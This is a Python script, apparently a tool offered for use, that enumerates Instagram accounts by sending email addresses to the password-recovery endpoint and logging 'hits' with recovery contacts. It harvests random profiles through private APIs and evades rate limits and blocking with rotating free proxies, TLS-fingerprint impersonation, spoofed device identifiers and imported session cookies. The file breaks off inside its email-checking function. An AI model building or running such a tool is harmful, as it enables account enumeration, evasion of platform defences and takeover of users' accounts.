#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ============================================================
#   INSTA CHECKER  v3.0
#                By 2019
# ============================================================
#  الفكرة: بدل "جلسة عشوائية + بروكسي عشوائي"، كل عامل عنده
#  هوية واحدة متكاملة (بروكسي + بصمة TLS + كوكيز + بصمة جهاز)
#  تولد مع بعض وتموت مع بعض. + حاكم معدل ذكي (AIMD)
#  + مسارات فحص متدرجة (رخيص -> ثقيل) + طابور استكمال SQLite
#  + واجهة طرفية آمنة على iSH (ASCII فقط، بدون truecolor)
# ============================================================

import argparse
import base64
import json
import os
import queue
import random
import re
import secrets
import shutil
import sqlite3
import subprocess
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

try:
    import requests
except ImportError:
    subprocess.run([sys.executable, "-m", "pip", "install", "--quiet", "requests"],
                   check=False)
    import requests

# curl_cffi اختياري: يعطينا بصمة TLS حقيقية (أكبر مكسب ضد الليمت)
try:
    from curl_cffi import requests as curl_requests
    HAVE_CURL = True
except Exception:
    curl_requests = None
    HAVE_CURL = False

# ============================================================
#  الإعدادات
# ============================================================
APP = "INSTA CHECKER"
VER = "v3.0"
AUTHOR = "By 2019"
DEV_NAME = "By 2019"
GIF_URL = (
    "https://cdn.discordapp.com/attachments/1580512610585944104/"
    "1582384086385950791/BF9763C4-2A73-4A32-A0D5-08D7C4913086.gif"
    "?ex=6b228d85&is=6b213c05&hm=971f3ad7a57179047eec2f2c69a2459ff58295882a23413491fbb84034be4568&"
)

MIN_FOLLOWERS = 1
MIN_USERNAME_LEN = 10
SKIP_UNDERSCORE = True
SKIP_BIO_KEYWORDS = ("threads",)

WORKERS = 5                 # عدد العوامل (= عدد الهويات الحية)
REQUEST_TIMEOUT = 15
IDENTITY_BUDGET = 12        # كم طلب للهوية قبل ما تتبدل بكوكيز جديدة
IDENTITY_REST = 180         # ثواني حجر الهوية اللي تنحظر
INFO_CACHE_MAX = 5000

RPS_START = 2.0             # بداية الحاكم الذكي
RPS_MIN = 0.5
RPS_MAX = 6.0
PENALTY_BASE = 4.0          # عقوبة أول ليمت (تتضاعف لو تكرر، حدها 45ث)

# كل ملفات البيانات تنزل جنب السكربت نفسه، مو في مجلد التشغيل الحالي
BASE_DIR = os.path.dirname(os.path.abspath(__file__))

PROXY_FILE = os.path.join(BASE_DIR, "proxies.txt")
ROUTES_FILE = os.path.join(BASE_DIR, "routes.json")
STATE_DB = os.path.join(BASE_DIR, "state.db")
HITS_FILE = os.path.join(BASE_DIR, "hits-2019.txt")
LEGACY_TOKEN_FILE = os.path.join(BASE_DIR, "gtokens.txt")

IG_WEB_APP_ID = "936619743392459"
IG_ANDROID_APP_ID = "567067343352427"
BLOKS_VERSION = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"

DOC_IDS = ["29609640381972919", "28036671149327607", "26672929172408668"]

ID_RANGES = [
    (1500000000, 3000000000),
    (3000000000, 6000000000),
    (6000000000, 11000000000),
    (11000000000, 20000000000),
    (20000000000, 43464475395),
    (43464475395, 50289297647),
    (50289297647, 57464707082),
    (57464707082, 64000000000),
    (64000000000, 75000000000),
]

UA_WEB = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

UA_APP = [
    "Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)",
    "Instagram 361.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-G991B; o1s; exynos2100; en_US; 621341289)",
]

TLS_PROFILES = ["chrome", "chrome124", "chrome120", "safari17_0"]

IG_BASE = "https://www.instagram.com"
IGI_BASE = "https://i.instagram.com"

STOP = threading.Event()
START_TIME = datetime.now()


def set_base(ig=None, igi=None):
    """للتجربة المحلية فقط (selftest)."""
    global IG_BASE, IGI_BASE
    if ig:
        IG_BASE = ig.rstrip("/")
    if igi:
        IGI_BASE = igi.rstrip("/")


# ============================================================
#  الطرفية  (آمنة على iSH: ASCII + ألوان 8/16 فقط)
# ============================================================
ANSI = {
    "reset": "\033[0m",
    "red": "\033[31m",
    "green": "\033[32m",
    "yellow": "\033[33m",
    "blue": "\033[34m",
    "magenta": "\033[35m",
    "cyan": "\033[36m",
    "white": "\033[37m",
    "bold": "\033[1m",
    "dim": "\033[2m",
}
ANSI_RE = re.compile(r"\033\[[0-9;]*m")


def vis_len(text):
    return len(ANSI_RE.sub("", text))


class UI(object):
    """طباعة آمنة: سطر حالة واحد يتحدث بـ \\r، ما فيه تحريك مؤشر ولا أسطر مكررة."""

    def __init__(self, plain=False):
        self.lock = threading.Lock()
        self.plain = bool(plain) or (not sys.stdout.isatty())
        self.color = (not self.plain) and os.environ.get("NO_COLOR") is None
        self.out = sys.stdout
        self.width = self._width()
        self._status_on = False
        self._last_status = 0.0

    # ---------- أدوات ----------
    def _width(self):
        try:
            w = shutil.get_terminal_size((80, 24)).columns
        except Exception:
            w = 80
        env = os.environ.get("COLUMNS")
        if env and env.isdigit():
            w = int(env)
        return max(24, min(w, 200))

    def paint(self, key, text):
        if not self.color:
            return text
        return ANSI.get(key, "") + text + ANSI["reset"]

    def _write(self, text):
        try:
            self.out.write(text)
            self.out.flush()
        except Exception:
            pass

    def _trim(self, text):
        """لا نسمح لأي سطر يتجاوز عرض الشاشة (سبب تكرار الأسطر في iSH)."""
        limit = self.width - 1
        if vis_len(text) <= limit:
            return text
        plain = ANSI_RE.sub("", text)
        return plain[:limit]

    # ---------- البانر ----------
    def banner(self, proxies, workers):
        lines = []
        title = "%s  %s" % (APP, VER)
        box_w = min(self.width - 2, 46)
        if box_w >= 28:
            title = title.center(box_w - 2)[:box_w - 2]
            bar = "+" + "-" * (box_w - 2) + "+"
            lines.append(self.paint("cyan", bar))
            lines.append(self.paint("cyan", "|") + self.paint("bold", title)
                         + self.paint("cyan", "|"))
            sub = (DEV_NAME).center(box_w - 2)[:box_w - 2]
            lines.append(self.paint("cyan", "|") + self.paint("magenta", sub)
                         + self.paint("cyan", "|"))
            lines.append(self.paint("cyan", bar))
        else:
            lines.append(self.paint("bold", title))
            lines.append(self.paint("magenta", DEV_NAME))

        tls = "curl" if HAVE_CURL else "req"
        pcount = str(len(proxies)) if proxies else "0"
        info = "%dw | %s proxy | %s" % (workers, pcount, tls)
        if len(info) > self.width - 2:
            info = "%dw %sp %s" % (workers, pcount, tls)
        if len(info) > self.width - 2:
            info = "%dw" % workers
        lines.append(self.paint("dim", info))
        with self.lock:
            for line in lines:
                self._write(self._trim(line) + "\n")

    # ---------- سطر الحالة ----------
    def status(self, snap, force=False):
        now = time.time()
        if self.plain:
            if not force and now - self._last_status < 30:
                return
            self._last_status = now
            self._write("[%s] %s\n" % (datetime.now().strftime("%H:%M:%S"),
                                       self._status_text(snap)))
            return
        line = self._status_colored(snap)
        if vis_len(line) > self.width - 1:
            line = self._status_text(snap)
        with self.lock:
            self._write("\r\033[K" + self._trim(line))
            self._status_on = True

    def _status_text(self, s):
        return ("HITS %d | GOOD %d | BAD %d | TAKEN %d | LIMIT %d | SKIP %d | "
                "%.1f rps | %s" % (s["hits"], s["good"], s["bad"], s["taken"],
                                   s["limit"], s["skipped"], s["rps"], s["clock"]))

    def _status_colored(self, s):
        p = self.paint
        return ("%s%d %s%d %s%d %s%d %s%d %s%d  %s%.1f/s %s%s" % (
            p("yellow", "H:"), s["hits"], p("green", "G:"), s["good"],
            p("red", "B:"), s["bad"], p("cyan", "T:"), s["taken"],
            p("magenta", "L:"), s["limit"], p("white", "S:"), s["skipped"],
            p("dim", "RPS "), s["rps"], p("dim", " "), s["clock"]))

    # ---------- حدث ----------
    def event(self, text):
        with self.lock:
            if self.plain:
                self._write(text + "\n")
            else:
                self._write("\r\033[K" + self._trim(text) + "\n")
                self._status_on = False


# ============================================================
#  الإحصائيات
# ============================================================
class Stats(object):
    FIELDS = ("hits", "good", "bad", "taken", "limit", "skipped")

    def __init__(self):
        self.lock = threading.Lock()
        self.hits = self.good = self.bad = 0
        self.taken = self.limit = self.skipped = 0
        self.mail = "None"

    def bump(self, name, n=1):
        with self.lock:
            setattr(self, name, getattr(self, name) + n)

    def set_mail(self, value):
        with self.lock:
            self.mail = (value or "None")[:40]

    def snapshot(self, rps=0.0):
        with self.lock:
            elapsed = int((datetime.now() - START_TIME).total_seconds())
            hh, rem = divmod(elapsed, 3600)
            mm, ss = divmod(rem, 60)
            return {
                "hits": self.hits, "good": self.good, "bad": self.bad,
                "taken": self.taken, "limit": self.limit, "skipped": self.skipped,
                "mail": self.mail, "rps": rps,
                "clock": "%02d:%02d:%02d" % (hh, mm, ss),
            }

    def total_checked(self):
        with self.lock:
            return self.good + self.bad + self.taken


STATS = Stats()


# ============================================================
#  الحاكم الذكي AIMD
# ============================================================
class Governor(object):
    def __init__(self, rps=RPS_START):
        self.lock = threading.Lock()
        self.rps = float(rps)
        self.next_at = 0.0
        self.pause_until = 0.0
        self.streak = 0
        self.win = 0
        self.last_limit = 0.0

    def wait(self):
        while not STOP.is_set():
            with self.lock:
                now = time.time()
                target = max(self.next_at, self.pause_until)
                if now >= target:
                    self.next_at = now + (1.0 / max(0.05, self.rps))
                    return
                delay = target - now
            time.sleep(min(0.4, max(0.02, delay)))

    def ok(self):
        with self.lock:
            self.streak = 0
            self.win += 1
            if self.win >= 6 and self.rps < RPS_MAX:
                self.rps = min(RPS_MAX, self.rps + 0.3)
                self.win = 0

    def nope(self):
        with self.lock:
            if time.time() - self.last_limit > 120:
                self.streak = 0
            self.last_limit = time.time()
            self.streak += 1
            self.win = 0
            self.rps = max(RPS_MIN, self.rps * 0.5)
            pen = min(45.0, PENALTY_BASE * (2 ** min(self.streak - 1, 3)))
            self.pause_until = max(self.pause_until, time.time() + pen)
            return pen

    def pause_left(self):
        with self.lock:
            return max(0.0, self.pause_until - time.time())

    def current_rps(self):
        with self.lock:
            return self.rps


GOV = Governor()


# ============================================================
#  البروكسي (المسارات)
# ============================================================
PROXY_SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&protocol=http&proxy_format=protocolipport&format=text",
]


class ProxyBook(object):
    def __init__(self):
        self.lock = threading.Lock()
        self.items = []          # [(proxy, latency)]
        self.rest = {}           # proxy -> ts
        self.cursor = 0

    def load(self, path=None):
        path = path or PROXY_FILE
        found = []
        if os.path.exists(path):
            try:
                with open(path, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        line = line.strip()
                        if not line or line.startswith("#"):
                            continue
                        if "://" not in line:
                            line = "http://" + line
                        found.append((line, 0.0))
            except Exception:
                pass
        with self.lock:
            self.items = found
        return found

    def count(self):
        with self.lock:
            return len(self.items)

    def pick(self, avoid=None):
        with self.lock:
            if not self.items:
                return None
            now = time.time()
            pool = [p for p, _ in self.items if self.rest.get(p, 0) <= now and p != avoid]
            if not pool:
                pool = [p for p, _ in self.items if self.rest.get(p, 0) <= now]
            if not pool:
                return min((p for p, _ in self.items),
                           key=lambda x: self.rest.get(x, 0))
            self.cursor = (self.cursor + 1) % len(pool)
            return pool[self.cursor]

    def mark_bad(self, proxy, seconds=IDENTITY_REST):
        if not proxy:
            return
        with self.lock:
            self.rest[proxy] = time.time() + seconds + random.random() * 20


PROXIES = ProxyBook()


def proxy_proxies_arg(proxy):
    if not proxy:
        return None
    return {"http": proxy, "https": proxy}


def validate_proxy(proxy, url=None, timeout=6.0):
    url = url or (IG_BASE + "/robots.txt")
    t0 = time.time()
    try:
        r = requests.get(url, proxies=proxy_proxies_arg(proxy), timeout=timeout,
                         headers={"User-Agent": random.choice(UA_WEB)})
        if r.status_code < 400:
            return True, round(time.time() - t0, 2)
    except Exception:
        pass
    return False, 0.0


def cmd_fetch_proxies(limit=300, threads=60, ui=None):
    """يسحب قوائم بروكسي عامة ويختبرها، ويحفظ الصالح منها فقط."""
    ui = ui or UI()
    ui.event(ui.paint("cyan", "fetching free proxy lists..."))
    raw = set()
    for src in PROXY_SOURCES:
        try:
            r = requests.get(src, timeout=20)
            for line in (r.text or "").splitlines():
                line = line.strip()
                if not line or ":" not in line:
                    continue
                m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3}:\d{2,5})", line)
                if m:
                    raw.add("http://" + m.group(1))
        except Exception:
            pass
    ui.event("collected %d candidates, testing..." % len(raw))
    alive = []

    reasons = {}

    def probe(p):
        try:
            ok, lat = validate_proxy(p)
        except Exception as e:
            reasons[type(e).__name__] = reasons.get(type(e).__name__, 0) + 1
            return None
        if not ok:
            reasons["dead"] = reasons.get("dead", 0) + 1
        return (p, lat) if ok else None

    with ThreadPoolExecutor(max_workers=max(4, threads)) as ex:
        for res in ex.map(probe, list(raw)[:800]):
            if res:
                alive.append(res)
    alive.sort(key=lambda x: x[1])
    alive = alive[:limit]
    with open(PROXY_FILE, "w", encoding="utf-8") as f:
        for p, _ in alive:
            f.write(p.replace("http://", "") + "\n")
    ui.event(ui.paint("green", "done: %d alive, saved to %s" % (len(alive), PROXY_FILE)))
    if not alive:
        tops = sorted(reasons.items(), key=lambda x: -x[1])[:3]
        ui.event(ui.paint("dim", "reasons: " + "  ".join("%s x%d" % t for t in tops)))
        ui.event(ui.paint("yellow", "free proxies are mostly dead vs IG - use residential/mobile."))
    return alive


def cmd_check_proxies(threads=60, ui=None):
    ui = ui or UI()
    items = PROXIES.load()
    if not items:
        ui.event(ui.paint("yellow", "no %s found" % PROXY_FILE))
        return
    ui.event("checking %d proxies..." % len(items))

    def probe(p):
        ok, lat = validate_proxy(p)
        return (p, lat, ok)

    good = []
    with ThreadPoolExecutor(max_workers=max(4, threads)) as ex:
        for p, lat, ok in ex.map(probe, [x[0] for x in items]):
            if ok:
                good.append((p, lat))
    good.sort(key=lambda x: x[1])
    with open(PROXY_FILE, "w", encoding="utf-8") as f:
        for p, _ in good:
            f.write(p.replace("http://", "") + "\n")
    ui.event(ui.paint("green", "alive: %d / %d" % (len(good), len(items))))
    for p, lat in good[:10]:
        ui.event("  %s  %ss" % (p.replace("http://", ""), lat))


# ============================================================
#  التخزين (استكمال + منع التكرار)
# ============================================================
class Store(object):
    def __init__(self, path=STATE_DB):
        self.lock = threading.Lock()
        self.db = sqlite3.connect(path, check_same_thread=False)
        self.db.execute("PRAGMA journal_mode=WAL")
        self.db.execute("PRAGMA synchronous=NORMAL")
        self.db.execute(
            "CREATE TABLE IF NOT EXISTS seen (mail TEXT PRIMARY KEY, "
            "username TEXT, followers INTEGER, result TEXT, ts REAL)")
        self.db.execute(
            "CREATE TABLE IF NOT EXISTS hits (mail TEXT PRIMARY KEY, "
            "rec TEXT, username TEXT, ts REAL)")
        self.db.execute("CREATE TABLE IF NOT EXISTS kv (k TEXT PRIMARY KEY, v TEXT)")
        self.db.commit()

    def already(self, mail):
        with self.lock:
            cur = self.db.execute("SELECT 1 FROM seen WHERE mail=?", (mail,))
            return cur.fetchone() is not None

    def mark(self, mail, username, followers, result):
        with self.lock:
            self.db.execute(
                "INSERT OR REPLACE INTO seen(mail, username, followers, result, ts) "
                "VALUES(?,?,?,?,?)", (mail, username, followers, result, time.time()))
            self.db.commit()

    def add_hit(self, mail, rec, username):
        with self.lock:
            self.db.execute(
                "INSERT OR REPLACE INTO hits(mail, rec, username, ts) VALUES(?,?,?,?)",
                (mail, rec or "", username, time.time()))
            self.db.commit()

    def counts(self):
        with self.lock:
            c1 = self.db.execute("SELECT COUNT(*) FROM seen").fetchone()[0]
            c2 = self.db.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
        return c1, c2


# ============================================================
#  كوكيز جاهزة (اختياري لكن أقوى شي)
# ============================================================
COOKIE_FILE = os.path.join(BASE_DIR, "cookies.txt")
COOKIE_JARS = []
COOKIE_LOCK = threading.Lock()
COOKIE_CURSOR = [0]


def load_cookies(path=COOKIE_FILE):
    """يقبل:
       1. سطر عادي:  sessionid=xxx; csrftoken=yyy; ds_user_id=123
       2. صيغة Netscape (تصدير المتصفح) - سطر لكل كوكي
       3. عدة حسابات مفصولة بسطر فاضي
    """
    jars = []
    if not os.path.exists(path):
        return jars
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            raw = f.read()
    except Exception:
        return jars

    blocks = [b for b in re.split(r"\n\s*\n", raw) if b.strip()]
    for block in blocks:
        jar = {}
        for line in block.splitlines():
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split("\t")
            if len(parts) >= 7:                      # Netscape
                jar[parts[5].strip()] = parts[6].strip()
                continue
            if "=" in line:
                for piece in line.split(";"):
                    if "=" in piece:
                        k, v = piece.split("=", 1)
                        k, v = k.strip(), v.strip()
                        if k:
                            jar[k] = v
        if jar:
            jars.append(jar)
    return jars


def apply_cookies(ident, jar):
    for k, v in jar.items():
        ck_set(ident.sess, k, v)
        if k == "csrftoken":
            ident.csrf = v
    ident.logged_in = True
    ident.warm = True


def next_jar():
    with COOKIE_LOCK:
        if not COOKIE_JARS:
            return None
        i = COOKIE_CURSOR[0] % len(COOKIE_JARS)
        COOKIE_CURSOR[0] += 1
        return COOKIE_JARS[i]


# ============================================================
#  الهوية الموحدة (Identity Unit)
# ============================================================
class Limit(Exception):
    pass


class Blocked(Exception):
    pass


def new_session():
    if HAVE_CURL:
        try:
            return curl_requests.Session(impersonate=random.choice(TLS_PROFILES))
        except Exception:
            pass
    s = requests.Session()
    ad = requests.adapters.HTTPAdapter(pool_connections=4, pool_maxsize=4,
                                       max_retries=0)
    s.mount("https://", ad)
    s.mount("http://", ad)
    return s


def ck_get(sess, name):
    try:
        v = sess.cookies.get(name)
        if v:
            return str(v)
    except Exception:
        pass
    try:
        d = sess.cookies.get_dict()
        if name in d:
            return str(d[name])
    except Exception:
        pass
    return ""


def ck_set(sess, name, value, domain=".instagram.com"):
    for kwargs in ({"domain": domain}, {}):
        try:
            sess.cookies.set(name, value, **kwargs)
            return True
        except Exception:
            continue
    return False


class Identity(object):
    """هوية واحدة متكاملة: بروكسي + TLS + كوكيز + بصمة جهاز. مستحيل نخلط بين هويتين."""

    def __init__(self, tag=0):
        self.tag = tag
        self.proxy = PROXIES.pick()
        self.sess = new_session()
        self.device_id = str(uuid.uuid4())
        self.family_id = str(uuid.uuid4())
        self.android_id = "android-" + secrets.token_hex(8)
        self.mid = base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip("=")
        self.csrf = ""
        self.lsd = ""
        self.ua_web = random.choice(UA_WEB)
        self.ua_app = random.choice(UA_APP)
        self.uses = 0
        self.health = 100
        self.warm = False
        self.logged_in = False
        self.lock = threading.Lock()
        self.born = time.time()
        jar = next_jar()
        if jar:
            apply_cookies(self, jar)

    # ---------- الطلبات ----------
    def request(self, method, url, **kw):
        kw.setdefault("timeout", REQUEST_TIMEOUT)
        if self.proxy:
            kw["proxies"] = proxy_proxies_arg(self.proxy)
        GOV.wait()
        with self.lock:
            self.uses += 1
        return self.sess.request(method, url, **kw)

    def close(self):
        try:
            self.sess.close()
        except Exception:
            pass

    # ---------- التسخين ----------
    def warm_up(self, force=False):
        """نزور الصفحة الرئيسية عادي وناخذ csrf + mid + lsd حقيقية.
        الهوية الباردة اللي تضرب API من أول طلب = محروقة."""
        if self.warm and not force:
            return True
        try:
            ck_set(self.sess, "mid", self.mid)
            r = self.request("GET", IG_BASE + "/", headers={
                "User-Agent": self.ua_web,
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "accept-language": "en-US,en;q=0.9",
                "sec-fetch-dest": "document",
                "sec-fetch-mode": "navigate",
                "sec-fetch-site": "none",
                "upgrade-insecure-requests": "1",
            })
            if r.status_code in (429, 403):
                raise Limit()
            html = r.text or ""
            if r.status_code >= 400 and not html:
                return False

            csrf = ck_get(self.sess, "csrftoken")
            mid = ck_get(self.sess, "mid")
            if mid:
                self.mid = mid
            lsd = ""
            m = re.search(r'"LSD",\[\],\{"token":"([^"]+)"', html)
            if m:
                lsd = m.group(1)
            else:
                m2 = re.search(r'"csrf_token":"([^"]+)"', html)
                if m2:
                    lsd = m2.group(1)
            if not csrf:
                csrf = "".join(random.choice(
                    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
                    for _ in range(32))
                ck_set(self.sess, "csrftoken", csrf)
            self.csrf = csrf
            if lsd:
                self.lsd = lsd
            self.warm = True
            return True
        except Limit:
            raise
        except Exception:
            return False

    def api_headers(self, extra=None):
        h = {
            "User-Agent": self.ua_app,
            "x-ig-app-id": IG_ANDROID_APP_ID,
            "x-ig-device-id": self.device_id,
            "x-ig-family-device-id": self.family_id,
            "x-ig-android-id": self.android_id,
            "x-mid": self.mid,
            "x-ig-capabilities": "36r/F/8=",
            "x-ig-connection-type": "WIFI",
            "accept-language": "en-US, en;q=0.9",
        }
        if extra:
            h.update(extra)
        return h

    def web_headers(self, extra=None):
        h = {
            "User-Agent": self.ua_web,
            "X-CSRFToken": self.csrf,
            "X-IG-App-ID": IG_WEB_APP_ID,
            "X-Requested-With": "XMLHttpRequest",
            "Origin": IG_BASE,
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
        }
        if extra:
            h.update(extra)
        return h

    def needs_rotation(self):
        return self.uses >= IDENTITY_BUDGET or self.health <= 25


# ============================================================
#  مسارات الفحص + تقييمها
# ============================================================
LIMIT_MARKERS = (
    "please wait a few minutes",
    "rate limit",
    "checkpoint_required",
    "feedback_required",
    "too many requests",
    "wait a few minutes",
    "try again later",
    "something went wrong",
)
FREE_MARKERS = ("no users found", "user_not_found", "no account", "couldn't find")


def classify(status, body):
    low = (body or "").lower()
    if status in (429, 403, 503):
        return "LIMIT"
    for m in LIMIT_MARKERS:
        if m in low:
            return "LIMIT"
    if status == 404:
        return "FREE"
    for m in FREE_MARKERS:
        if m in low:
            return "FREE"
    return "UNKNOWN"


class Routes(object):
    """مسارات ديناميكية: كل مسار له نقاط نجاح، والاداة تختار الأفضل تلقائيًا."""

    NAMES = ("id_info", "graphql", "reset", "profile")

    def __init__(self, path=ROUTES_FILE):
        self.lock = threading.Lock()
        self.path = path
        self.score = {n: {"ok": 1.0, "fail": 1.0} for n in self.NAMES}
        self.cool_until = {}
        self.load()

    def cool(self, name, seconds=300):
        """مسار ميت (429 أو HTML بدل JSON) -> وقّفه فترة بدل ما نخسر عليه."""
        with self.lock:
            self.cool_until[name] = max(self.cool_until.get(name, 0),
                                        time.time() + seconds)

    def is_alive(self, name):
        with self.lock:
            return self.cool_until.get(name, 0) <= time.time()

    def load(self):
        try:
            with open(self.path, "r", encoding="utf-8") as f:
                data = json.load(f)
            for k, v in data.items():
                if k in self.score and isinstance(v, dict):
                    self.score[k]["ok"] = float(v.get("ok", 1))
                    self.score[k]["fail"] = float(v.get("fail", 1))
        except Exception:
            pass

    def save(self):
        try:
            with open(self.path, "w", encoding="utf-8") as f:
                json.dump(self.score, f)
        except Exception:
            pass

    def rate(self, name):
        s = self.score.get(name, {"ok": 1.0, "fail": 1.0})
        return s["ok"] / (s["ok"] + s["fail"])

    def report(self, name, ok):
        with self.lock:
            s = self.score.setdefault(name, {"ok": 1.0, "fail": 1.0})
            if ok:
                s["ok"] = min(500.0, s["ok"] + 1)
            else:
                s["fail"] = min(500.0, s["fail"] + 1)
            # تلاشي تدريجي عشان ما يتجمد على مسار قديم
            for v in s.values():
                v *= 0.999

    def order(self, names):
        """يرتب المسارات بالأفضل، مع استكشاف 15%."""
        names = [n for n in names if self.is_alive(n)]
        if not names:
            return []
        if random.random() < 0.15:
            random.shuffle(names)
            return names
        return sorted(names, key=lambda n: self.rate(n), reverse=True)


ROUTES = Routes()


# ============================================================
#  جلب أسماء مستخدمين (عدة مصادر)
# ============================================================
LAST_STATUS = {}
LAST_HTML = {}


def _is_html(resp):
    """انستقرام يرد صفحة تسجيل دخول بكود 200 - هذا ليس نجاح."""
    body = (getattr(resp, "text", "") or "")[:200].lstrip().lower()
    if body.startswith("<!doctype html") or body.startswith("<html"):
        return True
    ct = ""
    try:
        ct = (resp.headers.get("content-type") or "").lower()
    except Exception:
        pass
    return "text/html" in ct


def rand_uid():
    lo, hi = random.choice(ID_RANGES)
    return random.randint(lo, hi)


def parse_user_json(data):
    if not isinstance(data, dict):
        return None
    u = data.get("user") or data.get("data", {}).get("user") or data
    if not isinstance(u, dict):
        return None
    name = u.get("username")
    if not name:
        return None
    return {
        "username": name,
        "followers": u.get("follower_count") or u.get("edge_followed_by", {}).get("count") or 0,
        "biography": (u.get("biography") or ""),
        "full_name": u.get("full_name") or "",
        "is_private": u.get("is_private"),
        "is_business": u.get("is_business"),
        "media_count": u.get("media_count") or 0,
        "pk": u.get("pk"),
    }


def route_id_info(ident):
    uid = rand_uid()
    r = ident.request("GET", "%s/api/v1/users/%d/info/" % (IGI_BASE, uid),
                      headers=ident.api_headers())
    LAST_STATUS["id_info"] = r.status_code
    LAST_HTML["id_info"] = _is_html(r)
    if r.status_code in (429, 403):
        raise Limit()
    if r.status_code != 200:
        return None
    try:
        return parse_user_json(r.json())
    except Exception:
        return None


def route_graphql(ident):
    uid = rand_uid()
    if not ident.warm_up():
        return None
    data = {
        "lsd": ident.lsd,
        "fb_api_caller_class": "RelayModern",
        "fb_api_req_friendly_name": "PolarisProfilePageContentQuery",
        "variables": json.dumps({
            "enable_integrity_filters": True,
            "id": str(uid),
            "__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider": True,
            "__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisProfileInformTreatmentBannerEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisProfileRingsGradientEnabledrelayprovider": True,
            "__relay_internal__pv__PolarisDSA16EntrypointEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider": True,
            "__relay_internal__pv__PolarisShortDramaEnabledrelayprovider": True,
        }),
        "server_timestamps": "true",
        "doc_id": random.choice(DOC_IDS),
    }
    r = ident.request("POST", IG_BASE + "/api/graphql", data=data,
                      headers=ident.web_headers({"Content-Type":
                                                 "application/x-www-form-urlencoded"}))
    LAST_STATUS["graphql"] = r.status_code
    LAST_HTML["graphql"] = _is_html(r)
    if r.status_code in (429, 403):
        raise Limit()
    if r.status_code != 200:
        return None
    body = (r.text or "").lstrip()
    if body.startswith("for (;;);"):
        body = body[9:]
    try:
        return parse_user_json(json.loads(body))
    except Exception:
        return None


HARVEST = {"id_info": route_id_info, "graphql": route_graphql}


def harvest(ident):
    names = ROUTES.order(HARVEST.keys())
    if not names:
        # كل مسارات الجلب ميتة: ننام شوي بدل ما نضرب هواء
        time.sleep(5.0)
        return None
    for name in names:
        try:
            user = HARVEST[name](ident)
        except Limit:
            ROUTES.report(name, False)
            ROUTES.cool(name, 120)
            raise
        except Exception:
            ROUTES.report(name, False)
            continue
        if LAST_HTML.get(name):
            # رد صفحة HTML بدل JSON = المسار يحتاج كوكيز أو محجوب
            ROUTES.report(name, False)
            ROUTES.cool(name, 240)
            continue
        ROUTES.report(name, bool(user))
        if user:
            return user
    return None


# ============================================================
#  فحص الايميل
# ============================================================
def route_reset(ident, mail):
    """المسار الأخف والأدق: فلو استعادة كلمة السر."""
    if not ident.warm_up():
        return "UNKNOWN", None
    r = ident.request(
        "POST", IG_BASE + "/api/v1/web/accounts/account_recovery_send_ajax/",
        data={"email_or_username": mail, "flow": "fxcal"},
        headers=ident.web_headers({
            "Content-Type": "application/x-www-form-urlencoded",
            "Referer": IG_BASE + "/accounts/password/reset/",
        }))
    LAST_STATUS["reset"] = r.status_code
    LAST_HTML["reset"] = _is_html(r)
    if r.status_code in (429, 403):
        raise Limit()
    body = r.text or ""
    verdict = classify(r.status_code, body)
    if verdict == "LIMIT":
        return "LIMIT", None
    if verdict == "FREE":
        return "FREE", None
    try:
        data = r.json()
    except Exception:
        return "UNKNOWN", None
    if isinstance(data, dict):
        if data.get("status") == "ok":
            rec = data.get("obfuscated_email") or data.get("contact_point") or ""
            return "HIT", rec
        msg = str(data.get("message") or "").lower()
        if "no users found" in msg or "cannot find" in msg or "can't find" in msg:
            return "FREE", None
        if data.get("error_type") in ("user_not_found", "no_users_found"):
            return "FREE", None
    return "UNKNOWN", None


def route_profile(ident, username):
    """المسار الاحتياطي: هل اسم المستخدم موجود."""
    if not ident.warm_up():
        return "UNKNOWN"
    r = ident.request(
        "GET", IG_BASE + "/api/v1/users/web_profile_info/?username=%s" % username,
        headers=ident.web_headers({"Referer": IG_BASE + "/%s/" % username}))
    LAST_STATUS["profile"] = r.status_code
    LAST_HTML["profile"] = _is_html(r)
    if r.status_code in (429, 403):
        raise Limit()
    if r.status_code == 404:
        return "FREE"
    if r.status_code != 200:
        return "UNKNOWN"
    try:
        data = r.json()
    except Exception:
        return "UNKNOWN"
    if isinstance(data, dict) and data.get("data"):
        return "EXISTS"
    return "UNKNOWN"


def check_mail(ident, mail):
    """يرجع HIT / EXISTS / FREE / UNKNOWN. يرفع Limit عند الحظر."""
    verdict, rec = route_reset(ident, mail)
    ROUTES.report("reset", verdict in ("HIT", "EXISTS", "FREE"))

